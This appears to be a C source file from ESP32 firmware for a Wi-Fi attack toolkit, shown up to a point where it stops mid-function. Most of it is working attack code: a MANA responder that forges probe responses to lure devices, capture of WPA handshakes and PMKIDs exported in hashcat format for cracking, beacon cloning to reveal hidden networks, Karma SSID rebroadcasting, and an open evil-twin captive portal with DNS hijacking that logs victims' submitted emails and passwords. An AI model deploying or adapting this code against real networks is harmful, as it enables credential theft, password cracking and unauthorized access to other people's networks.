/**
 * @file div_wifi.c
 * @brief Wi-Fi toolkit: hidden-SSID revealer, Karma, captive portal, packet monitor.
 *
 * Shares the radio with div_atk (same exclusive toolkit ownership).
 */
#include "div_wifi.h"

#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#include "esp_heap_caps.h"
#include "esp_http_server.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "lwip/inet.h"
#include "lwip/sockets.h"

#include "div_atk.h"
#include "div_store.h"

static const char *TAG = "DIV_WIFI";

#define CH_MIN 1
#define CH_MAX 13
#define MAX_REVEAL 8
#define MAX_KARMA 8
#define PCAP_FRAMES 192
#define PCAP_SNAPLEN 128

/* ───────────────────────── shared state ───────────────────────── */

static struct {
    bool inited;

    /* hidden SSID */
    bool hidden_run;
    uint8_t hidden_bssid[6];
    uint8_t hidden_ch;
    volatile uint32_t hidden_deauths;
    div_hidden_t revealed[MAX_REVEAL];
    volatile int revealed_n;

    /* karma */
    bool karma_run;
    volatile uint32_t karma_probes;
    char karma_ssid[MAX_KARMA][33];
    volatile int karma_ssid_n;
    uint32_t karma_last_pub;

    /* portal */
    bool portal_run;
    volatile uint32_t portal_hits;
    void *http;
    TaskHandle_t dns_task;

    /* monitor */
    bool mon_run;
    volatile uint32_t mgmt, ctrl, data;
    volatile uint32_t beacon, probe_req, deauth, assoc;
    volatile uint8_t mon_ch;
    uint32_t mon_last_hop;

    /* pcap ring */
    uint16_t pcap_len[PCAP_FRAMES];
    uint8_t *pcap_buf;          /* PCAP_FRAMES * PCAP_SNAPLEN, PSRAM */
    volatile int pcap_n;
    volatile uint32_t pcap_total;
} S;

/* ───────────────────────── helpers ───────────────────────── */

static void hop_channel(uint32_t interval_ms)
{
    uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
    if (now - S.mon_last_hop < interval_ms) return;
    S.mon_last_hop = now;
    uint8_t ch = S.mon_ch;
    ch = (ch >= CH_MAX) ? CH_MIN : (uint8_t)(ch + 1);
    S.mon_ch = ch;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

/* SSID IE = tag 0. Returns length or -1. */
static int parse_ssid_ie(const uint8_t *ies, int len, char *out, size_t out_sz)
{
    int i = 0;
    while (i + 2 <= len) {
        uint8_t tag = ies[i];
        uint8_t tlen = ies[i + 1];
        if (i + 2 + tlen > len) break;
        if (tag == 0 && tlen > 0) {
            size_t n = tlen < out_sz - 1 ? tlen : out_sz - 1;
            memcpy(out, ies + i + 2, n);
            out[n] = '\0';
            return (int)n;
        }
        i += 2 + tlen;
    }
    return -1;
}

static void remember_revealed(const char *ssid, const uint8_t *bssid)
{
    if (ssid == NULL || ssid[0] == '\0') return;
    int n = S.revealed_n;
    for (int i = 0; i < n; i++) {
        if (strcmp(S.revealed[i].ssid, ssid) == 0) return;
    }
    if (n >= MAX_REVEAL) return;
    size_t sl = strlen(ssid);
    if (sl > sizeof(S.revealed[n].ssid) - 1) sl = sizeof(S.revealed[n].ssid) - 1;
    memcpy(S.revealed[n].ssid, ssid, sl);
    S.revealed[n].ssid[sl] = '\0';
    memcpy(S.revealed[n].bssid, bssid, 6);
    S.revealed[n].channel = S.mon_ch;
    S.revealed_n = n + 1;
    ESP_LOGW(TAG, "SSID revealed: %s", ssid);
}

static void remember_probe(const char *ssid)
{
    if (ssid == NULL || ssid[0] == '\0') return;
    int n = S.karma_ssid_n;
    for (int i = 0; i < n; i++) {
        if (strcmp(S.karma_ssid[i], ssid) == 0) return;
    }
    if (n >= MAX_KARMA) return;
    size_t sl = strlen(ssid);
    if (sl > sizeof(S.karma_ssid[n]) - 1) sl = sizeof(S.karma_ssid[n]) - 1;
    memcpy(S.karma_ssid[n], ssid, sl);
    S.karma_ssid[n][sl] = '\0';
    S.karma_ssid_n = n + 1;
    ESP_LOGI(TAG, "probe: %s", ssid);
}

/* ═════════════ MANa：主动应答探测请求 ═════════════
 *
 * probe response(0x050) 在 IDF 5.5 白名单内。收到探测请求后立刻以同名 SSID
 * 回一个探测响应，客户端会认为"这个 AP 就在旁边"，从而主动关联上来。
 * 这是被动 KARMA（只听不回）的升级版，业界叫 MANA。
 */
typedef struct {
    uint8_t dst[6];
    char    ssid[33];
    uint8_t ch;
} mana_req_t;

static QueueHandle_t s_mana_q;
static volatile bool s_mana_run;
static volatile uint32_t s_mana_sent;
static uint8_t s_mana_bssid[6];

static int build_probe_resp(uint8_t *b, const char *ssid, const uint8_t *dst, uint8_t ch)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x50; *p++ = 0x00;              /* management / probe response */
    *p++ = 0x00; *p++ = 0x00;
    memcpy(p, dst, 6); p += 6;             /* DA = 请求的客户端 */
    memcpy(p, s_mana_bssid, 6); p += 6;    /* SA */
    memcpy(p, s_mana_bssid, 6); p += 6;    /* BSSID */
    *p++ = 0x00; *p++ = 0x00;

    memset(p, 0x00, 8); p += 8;            /* timestamp */
    *p++ = 0x64; *p++ = 0x00;              /* beacon interval 100 TU */
    *p++ = 0x21; *p++ = 0x04;              /* capability: ESS */

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch ? ch : 6;   /* DS parameter */
    return (int)(p - b);
}

static void mana_task(void *arg)
{
    (void)arg;
    mana_req_t r;
    uint8_t frame[160];

    while (s_mana_run) {
        if (xQueueReceive(s_mana_q, &r, pdMS_TO_TICKS(200)) != pdTRUE) continue;
        int n = build_probe_resp(frame, r.ssid, r.dst, r.ch);
        if (esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false) == ESP_OK) {
            s_mana_sent++;
        }
    }
    vTaskDelete(NULL);
}

bool div_mana_start(void)
{
    if (s_mana_run) return true;
    if (s_mana_q == NULL) {
        s_mana_q = xQueueCreate(16, sizeof(mana_req_t));
        if (s_mana_q == NULL) return false;
    }
    esp_wifi_get_mac(WIFI_IF_AP, s_mana_bssid);
    s_mana_sent = 0;
    s_mana_run = true;
    if (xTaskCreate(mana_task, "mana", 4096, NULL, 6, NULL) != pdPASS) {
        s_mana_run = false;
        return false;
    }
    ESP_LOGW(TAG, "MANA active responder started");
    return true;
}

void div_mana_stop(void) { s_mana_run = false; }
bool div_mana_running(void) { return s_mana_run; }
uint32_t div_mana_sent(void) { return s_mana_sent; }

/* ═════════════ WPA 握手 / PMKID 抓取 ═════════════
 *
 * 纯被动：只嗅探 EAPOL-Key 帧，不发任何帧，所以完全不受白名单限制。
 * M1 里能提到 PMKID，M2 里能提到 MIC + SNonce，组合后导出 hashcat 22000。
 */
#define CRACK_MAX       10
#define CRACK_EAPOL_MAX 256
#define SSID_CACHE_MAX  24

typedef struct {
    bool    used;
    uint8_t bssid[6], sta[6];
    char    ssid[33];
    uint8_t pmkid[16];  bool have_pmkid;
    uint8_t mic[16];    bool have_mic;
    uint8_t snonce[32];
    uint8_t anonce[32];
    uint8_t eapol[CRACK_EAPOL_MAX];
    int     eapol_len;
} crack_ent_t;

typedef struct { uint8_t bssid[6]; char ssid[33]; } ssid_cache_t;

static crack_ent_t  s_crack[CRACK_MAX];
static ssid_cache_t s_ssid_cache[SSID_CACHE_MAX];
static volatile bool s_crack_run;
static int s_crack_pmkid_n, s_crack_hs_n;

static void ssid_cache_put(const uint8_t *bssid, const char *ssid)
{
    if (ssid == NULL || ssid[0] == '\0') return;
    for (int i = 0; i < SSID_CACHE_MAX; i++) {
        if (s_ssid_cache[i].bssid[0] == 0) continue;
        if (memcmp(s_ssid_cache[i].bssid, bssid, 6) == 0) {
            size_t n1 = strlen(ssid); if (n1 > 32) n1 = 32;
            memcpy(s_ssid_cache[i].ssid, ssid, n1);
            s_ssid_cache[i].ssid[n1] = 0;
            return;
        }
    }
    for (int i = 0; i < SSID_CACHE_MAX; i++) {
        if (s_ssid_cache[i].bssid[0] == 0) {
            memcpy(s_ssid_cache[i].bssid, bssid, 6);
            memset(s_ssid_cache[i].ssid, 0, sizeof(s_ssid_cache[i].ssid));
            size_t n1 = strlen(ssid); if (n1 > 32) n1 = 32;
            memcpy(s_ssid_cache[i].ssid, ssid, n1);
            s_ssid_cache[i].ssid[n1] = 0;
            return;
        }
    }
}

static const char *ssid_cache_get(const uint8_t *bssid)
{
    for (int i = 0; i < SSID_CACHE_MAX; i++) {
        if (s_ssid_cache[i].bssid[0] == 0) continue;
        if (memcmp(s_ssid_cache[i].bssid, bssid, 6) == 0) return s_ssid_cache[i].ssid;
    }
    return NULL;
}

static crack_ent_t *crack_find(const uint8_t *ap, const uint8_t *sta, bool create)
{
    crack_ent_t *free_slot = NULL;
    for (int i = 0; i < CRACK_MAX; i++) {
        if (!s_crack[i].used) {
            if (free_slot == NULL) free_slot = &s_crack[i];
            continue;
        }
        if (memcmp(s_crack[i].bssid, ap, 6) == 0 &&
            memcmp(s_crack[i].sta, sta, 6) == 0) {
            return &s_crack[i];
        }
    }
    if (!create || free_slot == NULL) return NULL;
    memset(free_slot, 0, sizeof(*free_slot));
    free_slot->used = true;
    memcpy(free_slot->bssid, ap, 6);
    memcpy(free_slot->sta, sta, 6);
    return free_slot;
}

static void crack_eapol(const uint8_t *f, int len)
{
    if (!s_crack_run) return;

    int hl = ((f[0] & 0x80) != 0) ? 26 : 24;      /* QoS 多 2 字节 */
    if (len < hl + 8 + 99) return;

    const uint8_t *llc = f + hl;
    if (!(llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03 &&
          llc[6] == 0x88 && llc[7] == 0x8E)) return;

    const uint8_t *e = llc + 8;
    int elen = len - hl - 8;
    if (e[1] != 0x03 || e[4] != 0x02) return;     /* EAPOL-Key / RSN */

    uint16_t ki = (uint16_t)(e[5] | (e[6] << 8));
    bool ack = (ki & 0x0008) != 0;
    bool mic = (ki & 0x0100) != 0;

    uint8_t fromds = (f[1] & 0x02) != 0;
    const uint8_t *ap  = fromds ? (f + 10) : (f + 4);
    const uint8_t *sta = fromds ? (f + 4)  : (f + 10);

    crack_ent_t *ent = crack_find(ap, sta, true);
    if (ent == NULL) return;

    const char *nm = ssid_cache_get(ap);
    if (nm && nm[0]) {
        size_t nl = strlen(nm); if (nl > 32) nl = 32;
        memcpy(ent->ssid, nm, nl); ent->ssid[nl] = 0;
    }

    if (ack && !mic) {
        memcpy(ent->anonce, e + 17, 32);
        int kd_len = (int)(e[97] | (e[98] << 8));
        const uint8_t *kd = e + 99;
        if (kd_len > 0 && elen >= 99 + kd_len) {
            for (int i = 0; i + 22 <= kd_len; i++) {
                if (kd[i] == 0xDD && kd[i + 1] == 0x14 && kd[i + 2] == 0x00 &&
                    kd[i + 3] == 0x0F && kd[i + 4] == 0xAC && kd[i + 5] == 0x04) {
                    memcpy(ent->pmkid, kd + i + 6, 16);
                    if (!ent->have_pmkid) { s_crack_pmkid_n++; }
                    ent->have_pmkid = true;
                    break;
                }
            }
        }
    } else if (!ack && mic) {
        memcpy(ent->snonce, e + 17, 32);
        memcpy(ent->mic, e + 81, 16);
        int n = elen > CRACK_EAPOL_MAX ? CRACK_EAPOL_MAX : elen;
        memcpy(ent->eapol, e, n);
        ent->eapol_len = n;
        if (!ent->have_mic) { s_crack_hs_n++; }
        ent->have_mic = true;
    }
}

void div_crack_start(void)
{
    memset(s_crack, 0, sizeof(s_crack));
    s_crack_pmkid_n = 0;
    s_crack_hs_n = 0;
    s_crack_run = true;
    ESP_LOGW(TAG, "WPA capture started (passive)");
}

void div_crack_stop(void) { s_crack_run = false; }
bool div_crack_running(void) { return s_crack_run; }
int div_crack_pmkid_count(void) { return s_crack_pmkid_n; }
int div_crack_hs_count(void) { return s_crack_hs_n; }

static void hexcat(char *out, size_t out_len, const uint8_t *in, int n)
{
    static const char h[] = "0123456789abcdef";
    size_t o = strlen(out);
    for (int i = 0; i < n && o + 2 < out_len; i++) {
        out[o++] = h[in[i] >> 4];
        out[o++] = h[in[i] & 0x0f];
    }
    out[o] = '\0';
}

bool div_crack_save(char *path, size_t path_len)
{
    if (!div_store_init()) return false;

    static int seq;
    snprintf(path, path_len, DIV_STORE_ROOT "/captures/wpa_%04d.22000", ++seq);

    void *fh = div_store_open(path, "wb");
    if (fh == NULL) return false;

    char line[900];
    bool wrote = false;

    for (int i = 0; i < CRACK_MAX; i++) {
        crack_ent_t *e = &s_crack[i];
        if (!e->used) continue;
        if (!e->have_pmkid && !e->have_mic) continue;

        const char *ssid = e->ssid[0] ? e->ssid : "";

        if (e->have_pmkid) {
            snprintf(line, sizeof(line), "WPA*01*");
            hexcat(line, sizeof(line), e->pmkid, 16);
            snprintf(line + strlen(line), sizeof(line) - strlen(line),
                     "*%02x%02x%02x%02x%02x%02x*%02x%02x%02x%02x%02x%02x*",
                     e->bssid[0], e->bssid[1], e->bssid[2], e->bssid[3], e->bssid[4], e->bssid[5],
                     e->sta[0], e->sta[1], e->sta[2], e->sta[3], e->sta[4], e->sta[5]);
            strncat(line, ssid, sizeof(line) - strlen(line) - 1);
            strncat(line, "***\n", sizeof(line) - strlen(line) - 1);
            if (!div_store_put(fh, line, strlen(line))) { div_store_close(fh); return false; }
            wrote = true;
        }

        if (e->have_mic && e->eapol_len > 0) {
            snprintf(line, sizeof(line), "WPA*02*");
            hexcat(line, sizeof(line), e->mic, 16);
            snprintf(line + strlen(line), sizeof(line) - strlen(line),
                     "*%02x%02x%02x%02x%02x%02x*%02x%02x%02x%02x%02x%02x*",
                     e->bssid[0], e->bssid[1], e->bssid[2], e->bssid[3], e->bssid[4], e->bssid[5],
                     e->sta[0], e->sta[1], e->sta[2], e->sta[3], e->sta[4], e->sta[5]);
            strncat(line, ssid, sizeof(line) - strlen(line) - 1);
            strncat(line, "*", sizeof(line) - strlen(line) - 1);
            hexcat(line, sizeof(line), e->anonce, 32);
            strncat(line, "*", sizeof(line) - strlen(line) - 1);
            hexcat(line, sizeof(line), e->eapol, e->eapol_len);
            strncat(line, "*00\n", sizeof(line) - strlen(line) - 1);
            if (!div_store_put(fh, line, strlen(line))) { div_store_close(fh); return false; }
            wrote = true;
        }
    }

    div_store_close(fh);
    if (!wrote) {
        remove(path);
        return false;
    }
    ESP_LOGW(TAG, "wpa saved: pmkid=%d hs=%d", s_crack_pmkid_n, s_crack_hs_n);
    return true;
}

/* ───────────────────────── promiscuous callback ───────────────────────── */

static void wifi_sniff(void *buf, wifi_promiscuous_pkt_type_t type)
{
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    uint8_t fc0 = f[0];
    uint8_t ftype = (fc0 >> 2) & 0x03;
    uint8_t subtype = (fc0 >> 4) & 0x0f;

    if (ftype == 0) {
        S.mgmt++;
        if (subtype == 8) S.beacon++;
        else if (subtype == 4) S.probe_req++;
        else if (subtype == 12 || subtype == 10) S.deauth++;
        else if (subtype == 0 || subtype == 2) S.assoc++;
    } else if (ftype == 1) {
        S.ctrl++;
    } else if (ftype == 2) {
        S.data++;
    }

    /* hidden SSID: association frames from a client to the target BSSID */
    if (S.hidden_run && ftype == 0 && (subtype == 0 || subtype == 2) && len > 28) {
        const uint8_t *bssid = f + 16;
        if (memcmp(bssid, S.hidden_bssid, 6) == 0) {
            char ssid[33];
            if (parse_ssid_ie(f + 28, len - 28, ssid, sizeof(ssid)) > 0) {
                remember_revealed(ssid, bssid);
            }
        }
    }

    /* karma / MANA: probe requests carry the SSID the client is looking for */
    if (ftype == 0 && subtype == 4 && len > 24 && (S.karma_run || s_mana_run)) {
        if (S.karma_run) S.karma_probes++;
        char ssid[33];
        int sl = parse_ssid_ie(f + 24, len - 24, ssid, sizeof(ssid));
        if (sl > 0) {
            if (S.karma_run) remember_probe(ssid);
            /* MANA：主动回一个同名探测响应，让客户端主动连上来 */
            if (s_mana_run && s_mana_q != NULL && (f[10] & 0x01) == 0) {
                mana_req_t r;
                memcpy(r.dst, f + 10, 6);      /* SA = 请求的客户端 */
                memset(r.ssid, 0, sizeof(r.ssid));
                memcpy(r.ssid, ssid, (size_t)(sl > 32 ? 32 : sl));
                r.ch = S.mon_ch ? S.mon_ch : 6;
                xQueueSend(s_mana_q, &r, 0);   /* 满了就丢，不阻塞回调 */
            }
        }
    }

    /* 信标 / 探测响应：缓存 BSSID -> SSID，供握手导出时填 ESSID */
    if (ftype == 0 && (subtype == 8 || subtype == 5) && len > 36) {
        char ssid[33];
        if (parse_ssid_ie(f + 36, len - 36, ssid, sizeof(ssid)) > 0) {
            ssid_cache_put(f + 16, ssid);
        }
    }

    /* WPA 握手 / PMKID：只解析 EAPOL，不发帧 */
    if (s_crack_run && ftype == 2) {
        crack_eapol(f, len);
    }

    /* packet monitor: keep a bounded ring for PCAP export */
    if (S.mon_run && S.pcap_buf != NULL) {
        int slot = S.pcap_n;
        int n = len > PCAP_SNAPLEN ? PCAP_SNAPLEN : len;
        memcpy(S.pcap_buf + (size_t)slot * PCAP_SNAPLEN, f, n);
        S.pcap_len[slot] = (uint16_t)n;
        S.pcap_n = (slot + 1) % PCAP_FRAMES;
        S.pcap_total++;
    }
}

static void promiscuous_set(bool on)
{
    if (on) {
        wifi_promiscuous_filter_t filt = {
            .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_CTRL |
                           WIFI_PROMIS_FILTER_MASK_DATA,
        };
        esp_wifi_set_promiscuous_filter(&filt);
        esp_wifi_set_promiscuous_rx_cb(wifi_sniff);
        esp_wifi_set_promiscuous(true);
    } else {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
    }
}

/* ───────────────────────── init ───────────────────────── */

bool div_wifi_init(void)
{
    if (S.inited) return true;
    if (!div_atk_init()) return false;
    if (S.pcap_buf == NULL) {
        S.pcap_buf = heap_caps_malloc(PCAP_FRAMES * PCAP_SNAPLEN, MALLOC_CAP_SPIRAM);
        if (S.pcap_buf == NULL) {
            S.pcap_buf = malloc(PCAP_FRAMES * PCAP_SNAPLEN);
        }
    }
    S.mon_ch = 6;
    S.inited = true;
    return true;
}

/* ───────────────────────── hidden SSID ───────────────────────── */

bool div_hidden_start(void)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    div_ap_t aps[DIV_ATK_MAX_AP];
    int n = div_atk_scan_aps(aps, DIV_ATK_MAX_AP);

    int best = -1;
    for (int i = 0; i < n; i++) {
        bool hidden = (aps[i].ssid[0] == '\0');
        if (!hidden) continue;
        if (best < 0 || aps[i].rssi > aps[best].rssi) best = i;
    }
    if (best < 0) {
        ESP_LOGW(TAG, "no hidden AP found");
        return false;
    }

    memcpy(S.hidden_bssid, aps[best].bssid, 6);
    S.hidden_ch = aps[best].channel;
    S.hidden_deauths = 0;
    S.revealed_n = 0;
    S.hidden_run = true;

    promiscuous_set(true);
    esp_wifi_set_channel(S.hidden_ch, WIFI_SECOND_CHAN_NONE);

    /* ESP-IDF 5.5 的 esp_wifi_80211_tx() 不允许发 deauth(0x0c0)，
     * 没法主动把客户端踢下线。改用"克隆信标"：用目标 BSSID 广播空 SSID
     * 的信标（隐藏 AP 本来就是这么发的），诱使客户端重新关联，
     * 关联请求帧里就会带出真实 SSID。同时被动等待自然重连。 */
    div_atk_set_channel(S.hidden_ch);
    if (!div_atk_clone_start(S.hidden_bssid, "", 40)) {
        ESP_LOGW(TAG, "clone beacon failed, keep passive sniff only");
    }
    ESP_LOGW(TAG, "revealing hidden AP on ch%u", (unsigned)S.hidden_ch);
    return true;
}

void div_hidden_stop(void)
{
    if (!S.hidden_run) return;
    S.hidden_run = false;
    div_atk_stop_all();
    promiscuous_set(false);
}

bool div_hidden_running(void) { return S.hidden_run; }

int div_hidden_results(div_hidden_t *out, int max)
{
    int n = S.revealed_n;
    if (n > max) n = max;
    for (int i = 0; i < n; i++) out[i] = S.revealed[i];
    return n;
}

uint32_t div_hidden_deauths(void)
{
    uint32_t ok = 0;
    div_atk_stats(&ok, NULL, NULL);
    return ok;
}

/* ───────────────────────── Karma ───────────────────────── */

static void karma_publish(void)
{
    int n = S.karma_ssid_n;
    if (n <= 0) return;

    const char *list[MAX_KARMA];
    int m = 0;
    for (int i = 0; i < n && m < MAX_KARMA; i++) {
        if (S.karma_ssid[i][0]) list[m++] = S.karma_ssid[i];
    }
    if (m > 0) {
        div_atk_beacon_start(list, m, 80);
    }
}

bool div_karma_start(void)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    S.karma_probes = 0;
    S.karma_ssid_n = 0;
    memset(S.karma_ssid, 0, sizeof(S.karma_ssid));
    S.karma_run = true;
    S.karma_last_pub = 0;

    promiscuous_set(true);
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
    ESP_LOGW(TAG, "karma listening");
    return true;
}

void div_karma_stop(void)
{
    if (!S.karma_run) return;
    S.karma_run = false;
    div_atk_stop_all();
    promiscuous_set(false);
}

bool div_karma_running(void) { return S.karma_run; }

int div_karma_ssids(char out[][33], int max)
{
    int n = S.karma_ssid_n;
    if (n > max) n = max;
    for (int i = 0; i < n; i++) memcpy(out[i], S.karma_ssid[i], 33);
    return n;
}

uint32_t div_karma_probes(void) { return S.karma_probes; }

/** Called from the toolbox refresh timer: rotate harvested SSIDs into beacons. */
void div_karma_tick(void)
{
    if (!S.karma_run) return;
    uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
    if (now - S.karma_last_pub < 1500) return;
    S.karma_last_pub = now;
    karma_publish();
    hop_channel(400);
}

/* ───────────────────────── captive portal ───────────────────────── */

static const char PORTAL_HTML[] =
    "<!DOCTYPE html><html><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Wi-Fi Login</title><style>body{font-family:sans-serif;background:#111;"
    "color:#eee;margin:0;padding:24px}h2{color:#39ff14}input{width:100%;padding:10px;"
    "margin:6px 0;border-radius:6px;border:1px solid #333;background:#1b1b1b;color:#eee}"
    "button{width:100%;padding:12px;border:0;border-radius:6px;background:#39ff14;"
    "color:#000;font-weight:bold}</style></head><body><h2>Wi-Fi Login</h2>"
    "<p>Please sign in to continue.</p><form action='/go' method='post'>"
    "<input name=email placeholder='Email'><input name=pass placeholder='Password' type=password>"
    "<button>Connect</button></form><p style='color:#666;font-size:12px'>"
    "ESP-NOW walkie-talkie portal test page</p></body></html>";

static esp_err_t portal_get(httpd_req_t *req)
{
    S.portal_hits++;
    httpd_resp_set_type(req, "text/html");
    return httpd_resp_send(req, PORTAL_HTML, HTTPD_RESP_USE_STRLEN);
}

/* 各系统的"是否有网络"探测请求。返回 302 指向门户首页，
 * 系统才会判定"被劫持、需要登录"并自动弹窗。 */
static esp_err_t portal_probe(httpd_req_t *req)
{
    S.portal_hits++;
    httpd_resp_set_status(req, "302 Found");
    httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_send(req, NULL, 0);
}

static esp_err_t portal_post(httpd_req_t *req)
{
    S.portal_hits++;
    char buf[128];
    int n = httpd_req_recv(req, buf, sizeof(buf) - 1);
    if (n > 0) {
        buf[n] = '\0';
        ESP_LOGW(TAG, "portal submit: %s", buf);
        if (div_store_init()) {
            div_store_write(DIV_STORE_ROOT "/captures/portal.txt", buf, (size_t)n, true);
            div_store_write(DIV_STORE_ROOT "/captures/portal.txt", "\n", 1, true);
        }
    }
    httpd_resp_set_type(req, "text/html");
    return httpd_resp_send(req, "<html><body style='background:#111;color:#39ff14;"
                                 "font-family:sans-serif'><h2>Connected.</h2></body></html>",
                           HTTPD_RESP_USE_STRLEN);
}

static void dns_task(void *arg)
{
    (void)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        ESP_LOGE(TAG, "dns socket failed");
        S.dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons(53);
    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "dns bind failed");
        close(sock);
        S.dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    static const uint8_t answer[] = {
        0xc0, 0x0c,             /* pointer to question name */
        0x00, 0x01,             /* type A */
        0x00, 0x01,             /* class IN */
        0x00, 0x00, 0x00, 0x3c, /* ttl 60 */
        0x00, 0x04,             /* rdlength */
        192, 168, 4, 1,         /* 192.168.4.1 */
    };

    uint8_t buf[512];
    while (S.portal_run) {
        struct sockaddr_in from;
        socklen_t fl = sizeof(from);
        int n = recvfrom(sock, buf, sizeof(buf), 0, (struct sockaddr *)&from, &fl);
        if (n < 12) continue;

        buf[2] |= 0x80;   /* QR = response */
        buf[3] &= 0xF0;   /* RA=0, rcode=0 */
        buf[6] = 0x00;
        buf[7] = 0x01;    /* ANCOUNT = 1 */
        buf[8] = 0x00; buf[9] = 0x00;
        buf[10] = 0x00; buf[11] = 0x00;

        if (n + (int)sizeof(answer) < (int)sizeof(buf)) {
            memcpy(buf + n, answer, sizeof(answer));
            sendto(sock, buf, n + sizeof(answer), 0, (struct sockaddr *)&from, fl);
        }
    }
    close(sock);
    S.dns_task = NULL;
    vTaskDelete(NULL);
}

bool div_portal_start(const char *ssid)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    wifi_config_t ap = {0};
    const char *name = (ssid && ssid[0]) ? ssid : "Free_WiFi";
    strncpy((char *)ap.ap.ssid, name, sizeof(ap.ap.ssid) - 1);
    ap.ap.ssid_len = (uint8_t)strlen(name);
    ap.ap.channel = 6;
    ap.ap.max_connection = 4;
    ap.ap.authmode = WIFI_AUTH_OPEN;
    if (esp_wifi_set_config(WIFI_IF_AP, &ap) != ESP_OK) {
        ESP_LOGE(TAG, "ap config failed");
        return false;
    }

    S.portal_hits = 0;
    S.portal_run = true;

    httpd_config_t cfg = HTTPD_DEFAULT_CONFIG();
    cfg.server_port = 80;
    cfg.lru_purge_enable = true;
    httpd_handle_t srv = NULL;
    if (httpd_start(&srv, &cfg) != ESP_OK) {
        ESP_LOGE(TAG, "httpd start failed");
        S.portal_run = false;
        return false;
    }
    S.http = srv;

    /* 探测端点必须注册在通配符之前，否则会被通配处理函数吃掉 */
    httpd_uri_t probe_android = {.uri = "/generate_204",       .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_gen_204 = {.uri = "/gen_204",            .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_ios     = {.uri = "/hotspot-detect.html",.method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_ios2    = {.uri = "/library/test/success.html", .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_win     = {.uri = "/ncsi.txt",           .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_win2    = {.uri = "/connecttest.txt",    .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_captive = {.uri = "/redirect",           .method = HTTP_GET, .handler = portal_probe};

    httpd_uri_t get_root = {.uri = "/", .method = HTTP_GET, .handler = portal_get};
    httpd_uri_t get_any = {.uri = "/*", .method = HTTP_GET, .handler = portal_get};
    httpd_uri_t post_go = {.uri = "/go", .method = HTTP_POST, .handler = portal_post};

    httpd_register_uri_handler(srv, &probe_android);
    httpd_register_uri_handler(srv, &probe_gen_204);
    httpd_register_uri_handler(srv, &probe_ios);
    httpd_register_uri_handler(srv, &probe_ios2);
    httpd_register_uri_handler(srv, &probe_win);
    httpd_register_uri_handler(srv, &probe_win2);
    httpd_register_uri_handler(srv, &probe_captive);
    httpd_register_uri_handler(srv, &get_root);
    httpd_register_uri_handler(srv, &get_any);
    httpd_register_uri_handler(srv, &post_go);

    xTaskCreate(dns_task, "portal_dns", 4096, NULL, 4, &S.dns_task);
    ESP_LOGW(TAG, "portal up: %s", name);
    return true;
}

void div_portal_stop(void)
{
    if (!S.portal_run) return;
    S.portal_run = false;
    if (S.http) {
        httpd_stop((httpd_handle_t)S.http);
        S.http = NULL;
    }
    vTaskDelay(pdMS_TO_TICKS(120));   /* let the DNS task leave recvfrom */
    S.dns_task = NULL;
    div_atk_stop_all();
}

bool div_portal_running(void) { return S.portal_run; }

int div_portal_clients(void)
{
    wifi_sta_list_t list = {0};
    if (esp_wifi_ap_get_sta_list(&list) != ESP_OK) return 0;
    return list.num;
}

uint32_t div_portal_hits(void) { return S.portal_hits; }

/* ───────────────────────── packet monitor ───────────────────────── */

bool div_mon_start(void)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    S.mgmt = S.ctrl = S.data = 0;
    S.beacon = S.probe_req = S.deauth = S.assoc = 0;
    S.pcap_n = 0;
    S.pcap_total = 0;
    S.mon_ch = 1;
    S.mon_last_hop = 0;
    S.mon_run = true;

    promiscuous_set(true);
    esp_wifi_set_channel(S.mon_ch, WIFI_SECOND_CHAN_NONE);
    return true;
}

void div_mon_stop(void)
{
    if (!S.mon_run) return;
    S.mon_run = false;
    promiscuous_set(false);
}

void div_mon_get(div_mon_stats_t *out)
{
    if (out == NULL) return;
    out->mgmt = S.mgmt;
    out->ctrl = S.ctrl;
    out->data = S.data;
    out->beacon = S.beacon;
    out->probe_req = S.probe_req;
    out->deauth = S.deauth;
    out->assoc = S.assoc;
    out->channel = S.mon_ch;
    out->running = S.mon_run;
